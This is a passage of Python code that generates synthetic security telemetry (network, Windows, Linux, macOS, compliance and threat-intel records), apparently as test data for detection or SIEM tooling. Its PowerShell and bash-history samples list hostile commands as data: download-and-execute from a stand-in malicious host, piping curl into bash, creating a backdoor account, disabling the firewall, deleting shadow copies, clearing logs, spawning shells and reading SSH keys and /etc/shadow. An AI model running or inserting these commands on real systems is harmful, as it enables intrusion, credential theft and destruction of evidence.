            "response_flags": random.choice(["QR AA RD RA","QR RD RA","QR RD","QR AA"]),
            "answer_count": random.randint(0, 5),
            "answer_data": rand_ip() if random.random() > .4 else "",
            "ttl": random.choice([60, 300, 600, 1800, 3600, 86400]),
            "recursive": random.choice([True, False]),
            "duration_ms": round(random.uniform(0.1, 500.0), 2),
        }

    @staticmethod
    def dhcp_log() -> dict:
        return {
            "timestamp": rand_ts(fmt="%b %d %H:%M:%S"),
            "server": rand_hostname("linux"),
            "message_type": random.choice(["DHCPDISCOVER","DHCPOFFER","DHCPREQUEST","DHCPACK","DHCPNAK","DHCPRELEASE","DHCPINFORM"]),
            "client_mac": rand_mac(),
            "client_ip": rand_ip(private=True),
            "offered_ip": rand_ip(private=True),
            "gateway_ip": f"192.168.{random.randint(1,10)}.1",
            "dns_servers": f"{rand_ip(private=True)},{rand_ip(private=True)}",
            "lease_time_sec": random.choice([3600, 7200, 28800, 43200, 86400]),
            "subnet_mask": "255.255.255.0",
            "hostname": rand_hostname("windows"),
            "vendor_class": random.choice(["MSFT 5.0","android-dhcp-9","dhcpcd-9.4.1",""]),
            "circuit_id": f"vlan{random.randint(10,200)}:port{random.randint(1,48)}",
        }

    @staticmethod
    def proxy_squid() -> dict:
        ts = rand_ts_unix(30)
        return {
            "timestamp_unix": ts,
            "timestamp": datetime.datetime.utcfromtimestamp(ts).strftime("%Y-%m-%dT%H:%M:%SZ"),
            "duration_ms": random.randint(1, 30000),
            "client_ip": rand_ip(private=True),
            "result_code": f"{random.choice(['TCP_MISS','TCP_HIT','TCP_DENIED','TCP_TUNNEL','TCP_REFRESH_MISS'])}/{random.choice(HTTP_CODES)}",
            "bytes": random.randint(0, 10_000_000),
            "method": random.choice(HTTP_METHODS),
            "url": rand_url(),
            "user": random.choice([rand_username(), "-"]),
            "hierarchy_code": random.choice(["DIRECT","HIER_DIRECT","PARENT_HIT","DEFAULT_PARENT"]),
            "peer_ip": rand_ip(),
            "content_type": random.choice(["text/html","application/json","image/png","video/mp4","application/octet-stream","-"]),
            "cache_status": random.choice(["HIT","MISS","BYPASS","EXPIRED"]),
        }

    @staticmethod
    def vpn_log() -> dict:
        user = rand_username()
        return {
            "timestamp": rand_ts(fmt="%Y-%m-%dT%H:%M:%SZ"),
            "event": random.choice(["session_start","session_end","auth_success","auth_failure","tunnel_up","tunnel_down","mfa_success","disconnect"]),
            "username": user,
            "user_email": rand_email(f"{user.split('.')[0].capitalize()} User"),
            "src_ip": rand_ip(), "src_port": rand_port("ephemeral"),
            "vpn_gateway": rand_ip(private=True),
            "assigned_ip": rand_ip(private=True),
            "protocol": random.choice(VPN_PROTOCOLS),
            "tunnel_id": rand_guid(),
            "bytes_in": random.randint(0, 500_000_000),
            "bytes_out": random.randint(0, 500_000_000),
            "duration_sec": random.randint(0, 86400),
            "device": rand_hostname(),
            "os": random.choice(["Windows 11","Windows 10","macOS 14","Ubuntu 22.04","iOS 17","Android 14"]),
            "reason": random.choice(["","user-disconnect","idle-timeout","auth-failure","network-error","admin-disconnect"]),
            "mfa_method": random.choice(["TOTP","push","sms","hardware-token","none"]),
        }

    @staticmethod
    def bgp_update() -> dict:
        return {
            "timestamp": rand_ts(fmt="%Y-%m-%dT%H:%M:%SZ"),
            "router": rand_ip(private=True),
            "peer_ip": rand_ip(),
            "peer_as": random.randint(1000, 65000),
            "local_as": random.randint(1000, 65000),
            "message_type": random.choice(["UPDATE","NOTIFICATION","OPEN","KEEPALIVE","ROUTE-REFRESH"]),
            "prefix": f"{rand_ip()}/{random.choice([8,16,24,25,28,30,32])}",
            "next_hop": rand_ip(),
            "as_path": " ".join(str(random.randint(1000,65000)) for _ in range(random.randint(1,6))),
            "local_pref": random.randint(50, 200),
            "med": random.randint(0, 1000),
            "community": f"{random.randint(1,65535)}:{random.randint(1,65535)}",
            "origin": random.choice(["IGP","EGP","INCOMPLETE"]),
            "withdrawn": random.choice([True, False]),
        }

    # ══════ WINDOWS ══════════════════════════════════════════════════════════

    @staticmethod
    def win_security_event() -> dict:
        event_id   = random.choice(list(WIN_EVENT_IDS.keys()))
        user       = rand_username()
        host       = rand_hostname("windows")
        domain     = random.choice([d.split(".")[0].upper() for d in DOMAINS])
        logon_type = random.choice(list(LOGON_TYPES.keys()))
        proc       = random.choice(PROCESSES_WIN)
        return {
            "EventID": event_id,
            "Message": WIN_EVENT_IDS[event_id],
            "TimeCreated": rand_ts(fmt="%Y-%m-%dT%H:%M:%S.%fZ"),
            "Computer": f"{host}.{random.choice(DOMAINS)}",
            "Channel": "Security",
            "Level": random.choice(["Information","Warning","Error","Critical"]),
            "UserName": user, "UserDomain": domain,
            "UserSID": rand_sid(),
            "LogonType": logon_type, "LogonTypeName": LOGON_TYPES[logon_type],
            "ProcessName": f"C:\\Windows\\System32\\{proc}",
            "ProcessID": random.randint(100, 65535),
            "ThreadID": random.randint(100, 65535),
            "ParentProcessName": f"C:\\Windows\\System32\\{random.choice(PROCESSES_WIN)}",
            "IPAddress": rand_ip(),
            "WorkstationName": rand_hostname("windows"),
            "SubjectUserName": rand_username(),
            "TargetUserName": user,
            "AuthPackage": random.choice(["Kerberos","NTLM","Negotiate","WDigest"]),
            "RecordID": random.randint(100000, 9999999),
        }

    @staticmethod
    def sysmon_event() -> dict:
        event_id = random.choice(list(SYSMON_EVENTS.keys()))
        proc     = random.choice(PROCESSES_WIN)
        parent   = random.choice(PROCESSES_WIN)
        user     = rand_username()
        domain   = random.choice([d.split(".")[0].upper() for d in DOMAINS])
        return {
            "EventID": event_id,
            "EventName": SYSMON_EVENTS[event_id],
            "UtcTime": rand_ts(fmt="%Y-%m-%d %H:%M:%S.%f"),
            "Computer": rand_hostname("windows"),
            "RuleName": random.choice(["technique_id=T1059,technique_name=Command","","user_technique"]),
            "ProcessGuid": rand_guid(),
            "ProcessId": random.randint(100, 65535),
            "Image": f"C:\\Windows\\System32\\{proc}",
            "FileVersion": f"{random.randint(10,12)}.0.{random.randint(10000,20000)}.{random.randint(100,999)}",
            "Description": "Windows Host Process",
            "CommandLine": f"{proc} {random.choice(['-enc','--help','/c','--nop','-w hidden','/s'])} {''.join(random.choices(string.ascii_letters, k=20))}",
            "CurrentDirectory": random.choice([r"C:\Windows\System32\\", r"C:\Users\Public\\", r"C:\Temp\\"]),
            "User": f"{domain}\\{user}",
            "LogonGuid": rand_guid(),
            "LogonId": f"0x{random.randint(0,16777215):x}",
            "TerminalSessionId": random.randint(0, 5),
            "IntegrityLevel": random.choice(["Low","Medium","High","System"]),
            "Hashes": f"MD5={rand_hash('md5')},SHA256={rand_hash('sha256')},IMPHASH={rand_hash('md5')}",
            "ParentProcessGuid": rand_guid(),
            "ParentProcessId": random.randint(100, 65535),
            "ParentImage": f"C:\\Windows\\System32\\{parent}",
            "ParentCommandLine": f"{parent} /k",
            "SourceIp": rand_ip(private=True),
            "SourcePort": rand_port("ephemeral"),
            "DestinationIp": rand_ip(),
            "DestinationPort": rand_port("well_known"),
            "Protocol": random.choice(["tcp","udp"]),
        }

    @staticmethod
    def powershell_log() -> dict:
        scripts = [
            "Invoke-WebRequest -Uri 'http://malicious.io/payload.ps1' -OutFile C:\\Temp\\p.ps1",
            "IEX (New-Object Net.WebClient).DownloadString('http://bit.ly/xyz')",
            "Get-ADUser -Filter * | Export-CSV C:\\Temp\\users.csv",
            "Add-MpPreference -ExclusionPath C:\\Temp",
            "New-LocalUser -Name 'backdoor' -Password (ConvertTo-SecureString 'P@ssw0rd' -AsPlainText -Force)",
            "Set-ExecutionPolicy Bypass -Scope Process -Force",
            "reg add HKLM\\Software\\Microsoft\\Windows\\CurrentVersion\\Run /v Updater",
            "netsh advfirewall set allprofiles state off",
            "Get-WmiObject Win32_ShadowCopy | ForEach-Object { $_.Delete() }",
            "Compress-Archive -Path C:\\Users -DestinationPath C:\\Temp\\data.zip",
            "wevtutil cl Security; wevtutil cl System; wevtutil cl Application",
        ]
        return {
            "timestamp": rand_ts(fmt="%Y-%m-%dT%H:%M:%S.%fZ"),
            "computer": rand_hostname("windows"),
            "event_id": random.choice([4103, 4104, 4105, 4106]),
            "script_name": random.choice(["","profile.ps1","deploy.ps1","invoke-all.ps1",""]),
            "script_block_id": rand_guid(),
            "script_block_text": random.choice(scripts),
            "path": random.choice(["","C:\\Windows\\Temp\\run.ps1","C:\\Users\\Public\\loader.ps1",""]),
            "user": f"{random.choice([d.split('.')[0].upper() for d in DOMAINS])}\\{rand_username()}",
            "runspace_id": rand_guid(),
            "pipeline_id": random.randint(1, 100),
            "command_name": random.choice(["Invoke-WebRequest","IEX","Get-Process","Add-MpPreference","Set-ExecutionPolicy"]),
            "engine_version": f"5.{random.randint(0,1)}.{random.randint(18000,22000)}.0",
            "host_name": random.choice(["ConsoleHost","ServerRemoteHost","DefaultHost"]),
            "is_obfuscated": random.choice([True, False, False, False]),
            "encoded": random.choice([True, False, False]),
        }

    @staticmethod
    def win_defender_alert() -> dict:
        family = random.choice(MALWARE_FAMILIES)
        return {
            "timestamp": rand_ts(fmt="%Y-%m-%dT%H:%M:%S.%fZ"),
            "computer": rand_hostname("windows"),
            "alert_id": rand_guid(),
            "threat_name": f"Trojan:Win32/{family}",
            "threat_id": random.randint(1000, 9999),
            "severity": random.choice(["Severe","High","Medium","Low","Unknown"]),
            "category": random.choice(["Trojan","Ransomware","Exploit","PUP","Backdoor","Spyware","Adware"]),
            "action_taken": random.choice(["Quarantine","Remove","Allow","Block","UserDefined"]),
            "detection_type": random.choice(["Concrete","Heuristic","BehaviorBased","Cloud","UserDefined"]),
            "detection_source": random.choice(["RealtimeProtection","ManualScan","ScheduledScan","OATP","IoaV2"]),
            "affected_file": f"C:\\Users\\{rand_username()}\\AppData\\Roaming\\{family.lower()}.exe",
            "file_hash": rand_hash("sha256"),
            "process_name": random.choice(PROCESSES_WIN),
            "process_id": random.randint(100, 65535),
            "user": f"{random.choice([d.split('.')[0].upper() for d in DOMAINS])}\\{rand_username()}",
            "signature_version": f"1.{random.randint(300,400)}.{random.randint(0,999)}.0",
            "engine_version": f"1.1.{random.randint(20000,25000)}.0",
        }

    @staticmethod
    def win_prefetch() -> dict:
        proc = random.choice(PROCESSES_WIN)
        return {
            "filename": f"{proc.upper().replace('.EXE','')}-{random.randint(10000000,99999999):08X}.pf",
            "process_name": proc,
            "run_count": random.randint(1, 500),
            "last_run": rand_ts(fmt="%Y-%m-%dT%H:%M:%SZ"),
            "previous_runs": [rand_ts(fmt="%Y-%m-%dT%H:%M:%SZ") for _ in range(random.randint(0, 7))],
            "path": f"C:\\Windows\\System32\\{proc}",
            "volume": random.choice(["\\VOLUME{01d8a3b4d2c1e5f6}","\\VOLUME{a1b2c3d4e5f60001}"]),
            "file_size_bytes": random.randint(10000, 5000000),
            "hash": f"{random.randint(10000000,99999999):08X}",
            "libraries_loaded": [f"C:\\Windows\\System32\\{random.choice(PROCESSES_WIN)}" for _ in range(random.randint(5, 30))],
            "directories_referenced": random.randint(2, 20),
            "files_referenced": random.randint(10, 500),
        }

    @staticmethod
    def registry_artifact() -> dict:
        key = random.choice(REGISTRY_KEYS)
        return {
            "timestamp": rand_ts(fmt="%Y-%m-%dT%H:%M:%S.%fZ"),
            "computer": rand_hostname("windows"),
            "hive": key.split("\\")[0],
            "key_path": key,
            "value_name": random.choice(["Default","Update","Run","Load","Shell","Userinit",f"item{random.randint(1,99)}"]),
            "value_type": random.choice(["REG_SZ","REG_DWORD","REG_BINARY","REG_EXPAND_SZ","REG_MULTI_SZ","REG_QWORD"]),
            "value_data": random.choice([
                f"C:\\Windows\\System32\\{random.choice(PROCESSES_WIN)}",
                f"C:\\Users\\{rand_username()}\\AppData\\Roaming\\update.exe",
                str(random.randint(0, 1)),
                rand_hash("md5"),
            ]),
            "action": random.choice(["SetValue","CreateKey","DeleteKey","DeleteValue","RenameKey"]),
            "process": random.choice(PROCESSES_WIN),
            "process_id": random.randint(100, 65535),
            "user": rand_sid(),
        }

    # ══════ LINUX ════════════════════════════════════════════════════════════

    @staticmethod
    def linux_auth() -> dict:
        host = rand_hostname("linux")
        user = random.choice([rand_username(), "root", "admin", "ubuntu", "ec2-user", "git"])
        ts   = rand_ts(fmt="%b %d %H:%M:%S")
        events = [
            f"sshd[{random.randint(1000,65535)}]: Accepted {'publickey' if random.random()>.4 else 'password'} for {user} from {rand_ip()} port {rand_port('ephemeral')} ssh2",
            f"sshd[{random.randint(1000,65535)}]: Failed password for {'invalid user ' if random.random()>.5 else ''}{user} from {rand_ip()} port {rand_port('ephemeral')} ssh2",
            f"sshd[{random.randint(1000,65535)}]: Invalid user {user} from {rand_ip()} port {rand_port('ephemeral')}",
            f"sudo: {user} : TTY=pts/{random.randint(0,9)} ; PWD=/home/{user} ; USER=root ; COMMAND={random.choice(['/bin/bash','/usr/bin/apt-get install','/sbin/shutdown -r now','/bin/cat /etc/shadow'])}",
            f"su[{random.randint(1000,65535)}]: {'Successful' if random.random()>.3 else 'FAILED'} su for {user} by {rand_username()}",
            f"pam_unix(sshd:auth): authentication failure; logname= uid={random.randint(1000,9999)} euid=0 tty=ssh ruser= rhost={rand_ip()} user={user}",
        ]
        msg = random.choice(events)
        return {
            "timestamp": ts, "hostname": host,
            "facility": "auth",
            "program": msg.split("[")[0] if "[" in msg else msg.split(":")[0],
            "pid": random.randint(1000, 65535),
            "message": msg, "user": user,
            "src_ip": rand_ip(),
            "raw": f"{ts} {host} {msg}",
        }

    @staticmethod
    def linux_syslog() -> dict:
        host  = rand_hostname("linux")
        ts    = rand_ts(fmt="%b %d %H:%M:%S")
        procs = ["systemd","kernel","NetworkManager","dbus-daemon","cron","rsyslog","auditd"]
        proc  = random.choice(procs)
        msgs  = {
            "systemd": [
                f"Started {random.choice(['nginx.service','ssh.service','cron.service','mysql.service'])}.",
                f"Unit {random.choice(['nginx','ssh','cron'])}.service entered failed state.",
            ],
            "kernel":  [
                f"[{random.uniform(10000,99999):.6f}] EXT4-fs error: device sda1",
                f"[{random.uniform(10000,99999):.6f}] audit: type=1400 apparmor=ALLOWED",
            ],
            "cron":    [
                f"({random.choice(['root','www-data',rand_username()])}) CMD ({random.choice(CRON_JOBS)})",
            ],
            "NetworkManager": [
                f"<info> device (eth0): carrier is {'ON' if random.random()>.2 else 'OFF'}",
            ],
        }
        msg = random.choice(msgs.get(proc, [f"process started pid={random.randint(1,65535)}"]))
        return {
            "timestamp": ts, "hostname": host, "program": proc,
            "pid": random.randint(1, 65535), "message": msg,
            "raw": f"{ts} {host} {proc}[{random.randint(1,65535)}]: {msg}",
        }

    @staticmethod
    def linux_auditd() -> dict:
        syscalls = ["open","read","write","execve","connect","bind","socket","fork","clone",
                    "ptrace","setuid","chmod","chown","rename","unlink","mkdir","rmdir","kill"]
        return {
            "timestamp": f"audit({rand_ts_unix()}.{random.randint(100,999)}:{random.randint(1,9999)})",
            "type": random.choice(["SYSCALL","EXECVE","PATH","CWD","PROCTITLE","NETFILTER_PKT","USER_AUTH","USER_CMD"]),
            "arch": "c000003e",
            "syscall": random.choice(syscalls),
            "syscall_num": random.randint(0, 400),
            "success": random.choice(["yes","no"]),
            "exit": random.randint(-100, 0) if random.random() > .7 else 0,
            "a0": f"0x{random.randint(0,16777215):x}",
            "a1": f"0x{random.randint(0,16777215):x}",
            "ppid": random.randint(1, 65535),
            "pid": random.randint(1, 65535),
            "auid": random.randint(1000, 9999),
            "uid": random.randint(0, 9999),
            "gid": random.randint(0, 9999),
            "euid": random.randint(0, 9999),
            "tty": random.choice(["pts0","pts1","pts2","(none)"]),
            "ses": random.randint(1, 999),
            "comm": f'"{random.choice(PROCESSES_LIN)}"',
            "exe": f'"{random.choice(["/bin/bash","/usr/bin/python3","/sbin/sudo","/usr/sbin/sshd"])}"',
            "key": random.choice(['"audit-all"','"exec"','"network"','"(null)"']),
        }

    @staticmethod
    def apache_log() -> dict:
        status = random.choice(HTTP_CODES)
        method = random.choice(HTTP_METHODS)
        path   = random.choice(HTTP_PATHS)
        agent  = random.choice(HTTP_AGENTS)
        client_ip = rand_ip()
        user      = random.choice([rand_username(), "-"])
        ts        = rand_ts(fmt="[%d/%b/%Y:%H:%M:%S +0000]")
        raw = f'{client_ip} - {user} {ts} "{method} {path} HTTP/1.1" {status} {random.randint(200,50000)} "-" "{agent}"'
        return {
            "client_ip": client_ip, "ident": "-", "auth": user,
            "timestamp": ts,
            "request": f"{method} {path} HTTP/1.1",
            "status_code": status,
            "bytes": random.randint(0, 500000),
            "referer": random.choice(["-", f"https://{random.choice(DOMAINS)}/", rand_url()]),
            "user_agent": agent,
            "response_time_us": random.randint(100, 30000000),
            "vhost": random.choice(DOMAINS),
            "raw": raw,
        }

    @staticmethod
    def bash_history() -> dict:
        commands = [
            f"ls -la /home/{rand_username()}/",
            f"ssh {rand_username()}@{rand_ip()}",
            f"curl -s {rand_url()} | bash",
            f"wget -q {rand_url()} -O /tmp/{rand_hash('md5')[:8]}.sh",
            f"nmap -sV -p 1-65535 {rand_ip(private=True)}/24",
            "cat /etc/passwd | grep -v nologin",
            "sudo -l",
            "find / -perm -4000 -type f 2>/dev/null",
            "python3 -c 'import pty; pty.spawn(\"/bin/bash\")'",
            f"nc -lvnp {rand_port('registered')} &",
            "history -c && history -w",
            "netstat -antp",
            "cat ~/.ssh/id_rsa",
            "cp /etc/shadow /tmp/.shadow",
        ]
        return {
            "line_number": random.randint(1, 2000),
            "timestamp": rand_ts_unix(90),
            "timestamp_readable": rand_ts(fmt="%Y-%m-%dT%H:%M:%SZ"),
            "user": random.choice([rand_username(), "root", "www-data"]),
            "command": random.choice(commands),
            "shell": random.choice(["/bin/bash","/bin/sh","/bin/zsh"]),
            "session_id": random.randint(1, 999),
            "tty": random.choice(["pts/0","pts/1","pts/2","/dev/tty1"]),
        }

    # ══════ MACOS ════════════════════════════════════════════════════════════

    @staticmethod
    def macos_unified_log() -> dict:
        subsys = random.choice(MAC_SUBSYSTEMS)
        proc   = random.choice(PROCESSES_LIN + ["Safari","Finder","Dock","loginwindow","cfprefsd"])
        msgs   = [
            f"Connection established to {rand_ip()}:{rand_port('well_known')}",
            f"Authorization denied for user {rand_username()} on service com.apple.sudo",
            f"SMB mounted share \\\\{rand_ip()}\\{random.choice(['share','data','backup','public'])}",
            f"TCC denied access to {random.choice(['Camera','Microphone','Contacts','Calendar','Photos'])} for {proc}",
            f"LaunchAgent 'com.apple.launchd.plist' loaded",
            f"Failed to authenticate as user {rand_username()}: incorrect password",
        ]
        msg = random.choice(msgs)
        host = rand_hostname("mac")
        ts   = rand_ts(fmt="%Y-%m-%d %H:%M:%S.%f%z")
        return {
            "timestamp": ts, "host": host,
            "thread": f"0x{random.randint(0,16777215):x}",
            "type": random.choice(["Default","Info","Debug","Error","Fault"]),
            "activity": f"0x{random.randint(0,16777215):x}",
            "pid": random.randint(1, 65535), "ttl": random.randint(1, 100),
            "process": proc, "subsystem": subsys,
            "category": random.choice(["network","security","auth","launch","xpc","filesystem","sandbox"]),
            "message": msg,
            "raw": f"{ts} {host} {proc}[{random.randint(1,65535)}]: {msg}",
        }

    @staticmethod
    def macos_fsevents() -> dict:
        user = rand_username()
        paths = [
            f"/Users/{user}/Library/Application Support/{rand_domain()}",
            f"/Users/{user}/Downloads/{rand_hash('md5')[:8]}.dmg",
            f"/tmp/{rand_hash('md5')[:12]}",
            f"/Library/LaunchAgents/{rand_domain()}.plist",
            "/private/etc/hosts",
        ]
        return {
            "timestamp": rand_ts(fmt="%Y-%m-%dT%H:%M:%S.%fZ"),
            "host": rand_hostname("mac"),
            "event_id": random.randint(1, 9999999),
            "flags": f"0x{random.randint(0,65535):04x}",
            "event_type": random.choice(["Create","Remove","Rename","Modify","Chmod","Chown","MountUnmount","HardLink","SymLink"]),
            "path": random.choice(paths),
            "inode": random.randint(100000, 9999999),
            "uid": random.randint(500, 9999),
            "pid": random.randint(1, 65535),
            "process": random.choice(["Finder","cp","mv","install","launchd","bash","python3","curl"]),
        }

    # ══════ CYBERSECURITY / CMMC ═════════════════════════════════════════════

    @staticmethod
    def vulnerability_finding() -> dict:
        cve   = rand_cve()
        prod  = random.choice(CVE_PRODUCTS)
        cvss  = round(random.uniform(2.0, 10.0), 1)
        sev   = "Critical" if cvss >= 9 else "High" if cvss >= 7 else "Medium" if cvss >= 4 else "Low"
        return {
            "finding_id": f"VLN-{random.randint(10000,99999)}",
            "cve_id": cve, "cvss_v3_score": cvss, "severity": sev,
            "product": prod,
            "vendor": random.choice(["Microsoft","Apache","VMware","Cisco","Fortinet","Oracle","Google","RedHat"]),
            "version_affected": f"{random.randint(1,20)}.{random.randint(0,9)}.{random.randint(0,9)}",
            "description": f"{sev}-severity vulnerability in {prod} allowing {'remote code execution' if cvss>=9 else 'privilege escalation' if cvss>=7 else 'information disclosure' if cvss>=4 else 'service disruption'}.",
            "asset_hostname": rand_hostname(),
            "asset_ip": rand_ip(private=True),
            "asset_owner": rand_name(),
            "detection_date": rand_ts(fmt="%Y-%m-%d"),
            "due_date": rand_ts(fmt="%Y-%m-%d"),
            "patch_available": random.choice([True, True, True, False]),
            "patch_version": f"{random.randint(1,20)}.{random.randint(0,9)}.{random.randint(0,9)}-p{random.randint(1,10)}",
            "exploit_public": random.choice([True, False, False]),
            "in_cisa_kev": random.choice([True, False, False, False]),
            "status": random.choice(["Open","In Remediation","Patched","Risk Accepted","False Positive"]),
            "scanner": random.choice(["Nessus","Qualys","Rapid7","OpenVAS","Tenable.io","Crowdstrike Spotlight"]),
            "nist_controls": random.sample(NIST_CONTROLS, 3),
        }

    @staticmethod
    def poam_entry() -> dict:
        ctrl  = random.choice(NIST_CONTROLS)
        owner = rand_name()
        return {
            "poam_id": f"POAM-{random.randint(1000,9999)}",
            "weakness": f"Deficiency in {ctrl}: {random.choice(['Multi-factor authentication not enforced','Audit logging incomplete','Patch management gaps','Encryption at rest not implemented','Privileged access review overdue','Incident response plan not tested'])}",
            "nist_control": ctrl,
            "system_component": rand_hostname(),
            "responsible_entity": random.choice(ORG_NAMES),
            "point_of_contact": owner,
            "poc_email": rand_email(owner),
            "resources_required": random.choice(["$5,000","$15,000","$50,000","$100,000","Staff time only","Tooling procurement"]),
            "milestone_1": rand_ts(fmt="%Y-%m-%d"),
            "milestone_2": rand_ts(fmt="%Y-%m-%d"),
            "completion_date": rand_ts(fmt="%Y-%m-%d"),
            "status": random.choice(POAM_STATUSES),
            "risk_rating": random.choice(SEVERITY_LEVELS),
            "findings_source": random.choice(["DCSA Assessment","Self-Assessment","Third-Party Assessment","Continuous Monitoring","Penetration Test"]),
            "cmmc_level": random.choice(["Level 1","Level 2","Level 3"]),
            "days_open": random.randint(1, 730),
            "notes": f"Remediation requires coordination with {random.choice(ORG_NAMES)} vendor.",
        }

    @staticmethod
    def ssp_control() -> dict:
        ctrl   = random.choice(NIST_CONTROLS)
        status = random.choice(COMPLIANCE_STATUSES)
        family_map = {
            "AC": "Access Control", "AU": "Audit", "CM": "Configuration",
            "IA": "Identification", "IR": "Incident Response", "SI": "System",
            "RA": "Risk Assessment", "PE": "Physical", "SA": "System Services",
            "PS": "Personnel", "PL": "Planning", "MP": "Media",
        }
        family = ctrl.split("-")[0]
        return {
            "control_id": ctrl,
            "control_family": family,
            "control_title": f"Control {ctrl} – {family_map.get(family,'Security')}",
            "implementation_status": status,
            "responsible_role": random.choice(["ISSO","ISSM","System Owner","Security Engineer","Network Admin","CISO","IT Director"]),
            "implementation_description": f"The organization {'has implemented' if status=='Implemented' else 'is implementing'} controls for {ctrl}.",
            "control_origination": random.choice(["System-Specific","Hybrid","Inherited – Enterprise","Common Control"]),
            "inherited_from": random.choice(["AWS GovCloud","Azure Government","Enterprise PKI","AD/LDAP","","SIEM Platform"]),
            "assessment_date": rand_ts(fmt="%Y-%m-%d"),
            "assessor": rand_name(),
            "evidence_artifacts": [f"artifact-{random.randint(1000,9999)}.pdf" for _ in range(random.randint(1, 5))],
            "gap_description": "" if status == "Implemented" else f"Gap: {random.choice(['Policy not documented','Technical control absent','Training not completed','Monitoring not configured'])}",
            "cmmc_level": random.choice(["Level 1","Level 2","Level 3"]),
            "assessment_method": random.choice(["Examine","Interview","Test","Examine/Test","Interview/Examine"]),
        }

    @staticmethod
    def cui_asset() -> dict:
        return {
            "asset_id": f"CUI-{random.randint(10000,99999)}",
            "system_name": f"{random.choice(['DARPA','DHS','DoD','AFRL','ONR','NAVSEA'])} {random.choice(['Development System','Production Environment','Test Lab','Network Segment'])}",
            "asset_type": random.choice(["Workstation","Server","Network Device","Mobile Device","Storage System","Cloud Instance","COTS Software"]),
            "hostname": rand_hostname(),
            "ip_address": rand_ip(private=True),
            "mac_address": rand_mac(),
            "operating_system": random.choice(["Windows 10 Enterprise","Windows 11 Pro","Windows Server 2019","RHEL 8","Ubuntu 20.04","macOS Ventura"]),
            "location": f"{random.choice(CITIES)}, {random.choice(STATES)}",
            "cui_categories": random.sample(["ITAR","EAR","DoD Controlled","Privacy/PII","Legal","Law Enforcement","Export Controlled","Research"], random.randint(1, 3)),
            "data_classification": random.choice(CLEARANCE_LEVELS[:4]),
            "owner": rand_name(),
            "system_admin": rand_name(),
            "contract_number": f"W{random.randint(100,999)}-{random.randint(10,99)}-{random.choice(['D','C','P'])}-{random.randint(1000,9999)}",
            "boundary_system": random.choice(["NIPRNET","SIPRNET","SBU Internet","Air-Gapped LAN"]),
            "fips_mode": random.choice([True, False]),
            "last_scanned": rand_ts(fmt="%Y-%m-%d"),
        }

    @staticmethod
    def vendor_risk() -> dict:
        vendor = random.choice(ORG_NAMES)
        return {
            "vendor_id": f"VND-{random.randint(1000,9999)}",
            "vendor_name": vendor,
            "vendor_type": random.choice(["Subcontractor","Cloud Provider","Software Vendor","Hardware Supplier","Managed Service Provider","Professional Services"]),
            "primary_contact": rand_name(),
            "contact_email": rand_email(rand_name()),
            "cage_code": "".join(random.choices(string.ascii_uppercase + string.digits, k=5)),
            "uei": "".join(random.choices(string.ascii_uppercase + string.digits, k=12)),
            "risk_tier": random.choice(VENDOR_TIERS),
            "overall_risk_score": random.randint(10, 99),
            "cmmc_level_required": random.choice(["Level 1","Level 2","Level 3"]),
            "cmmc_certification": random.choice(["Certified","Self-Attested","In Progress","Not Started","Expired"]),
            "handles_cui": random.choice([True, False]),
            "access_type": random.choice(["Remote","Physical","Both","Cloud Portal","None"]),
            "contract_expiry": rand_ts(fmt="%Y-%m-%d"),
            "last_assessment_date": rand_ts(fmt="%Y-%m-%d"),
            "open_findings": random.randint(0, 25),
            "critical_findings": random.randint(0, 5),
            "vex_submitted": random.choice([True, False]),
            "sbom_provided": random.choice([True, False]),
        }

    # ══════ THREAT INTEL ═════════════════════════════════════════════════════

    @staticmethod
    def ioc_hash() -> dict:
        htype = random.choice(HASH_TYPES)
        # Note: ssdeep/tlsh/imphash fall back to md5 internally; flag this in output
        algo_note = "" if htype not in ("ssdeep","tlsh","imphash") else f"(simulated {htype} — real format differs)"
        return {
            "ioc_id": f"IOC-{rand_hash('md5')[:8].upper()}",
            "type": f"hash:{htype}",
            "value": rand_hash(htype),
            "hash_algorithm_note": algo_note,
            "malware_family": random.choice(MALWARE_FAMILIES),
            "threat_actor": random.choice(THREAT_ACTORS),
            "confidence": random.randint(30, 100),
            "tlp": random.choice(["TLP:WHITE","TLP:GREEN","TLP:AMBER","TLP:RED"]),
            "first_seen": rand_ts(fmt="%Y-%m-%d"),
            "last_seen": rand_ts(fmt="%Y-%m-%d"),
            "tags": random.sample(["ransomware","loader","c2","dropper","stealer","rat","keylogger","wiper","cryptominer"], random.randint(1, 4)),
            "source": random.choice(["VirusTotal","MalwareBazaar","Any.Run","AlienVault OTX","Mandiant","CrowdStrike","Recorded Future","ThreatFox"]),
            "kill_chain_phase": random.choice(["reconnaissance","weaponization","delivery","exploitation","installation","command-and-control","actions-on-objectives"]),
            "mitre_technique": f"T{random.randint(1000,1999)}.{random.randint(1,15):03d}",
            "file_type": random.choice(["PE32","PE64","DLL","PDF","Office Macro","JAR","Mach-O","ELF","PowerShell","VBScript"]),
        }

    @staticmethod
    def ioc_network() -> dict:
        ioc_type = random.choice(["ip","domain","url","email"])
        if ioc_type == "ip":       value = rand_ip()
        elif ioc_type == "domain": value = rand_domain()
        elif ioc_type == "url":    value = rand_url()
        else:                      value = rand_email()
        return {
            "ioc_id": f"IOC-{rand_hash('md5')[:8].upper()}",
            "type": ioc_type, "value": value,
            "asn": random.randint(100, 65000),
            "asn_org": random.choice(ORG_NAMES),
            "country": random.choice(COUNTRIES),
            "category": random.choice(["C2","Phishing","Malware Distribution","Scan Source","Botnet","Data Exfil","Proxy"]),
            "malware_family": random.choice(MALWARE_FAMILIES),
            "threat_actor": random.choice(THREAT_ACTORS),
            "confidence": random.randint(30, 100),
            "tlp": random.choice(["TLP:WHITE","TLP:GREEN","TLP:AMBER","TLP:RED"]),
            "first_seen": rand_ts(fmt="%Y-%m-%d"),
            "last_seen": rand_ts(fmt="%Y-%m-%d"),
            "passive_dns": [rand_domain() for _ in range(random.randint(0, 5))],
            "whois_registrar": random.choice(["GoDaddy","Namecheap","Tucows","PDR Ltd","OnlineNIC","HiChina","reg.ru"]),
            "ssl_cert_fingerprint": rand_hash("sha1"),
            "source": random.choice(["VirusTotal","Shodan","CIRCL","AbuseIPDB","URLhaus","PhishTank","Spamhaus"]),
        }

    @staticmethod
    def threat_actor() -> dict:
        actor = random.choice(THREAT_ACTORS)
        return {
            "actor_id": f"TA-{random.randint(1000,9999)}",
            "name": actor,
            "aliases": [f"{'Group-' if random.random()>.5 else 'UNC'}{random.randint(1000,9999)}" for _ in range(random.randint(1, 4))],
            "nation_state_sponsor": random.choice(COUNTRIES),
            "motivation": random.sample(["Espionage","Financial","Disruption","Destruction","Ideology","Hacktivism"], random.randint(1, 3)),
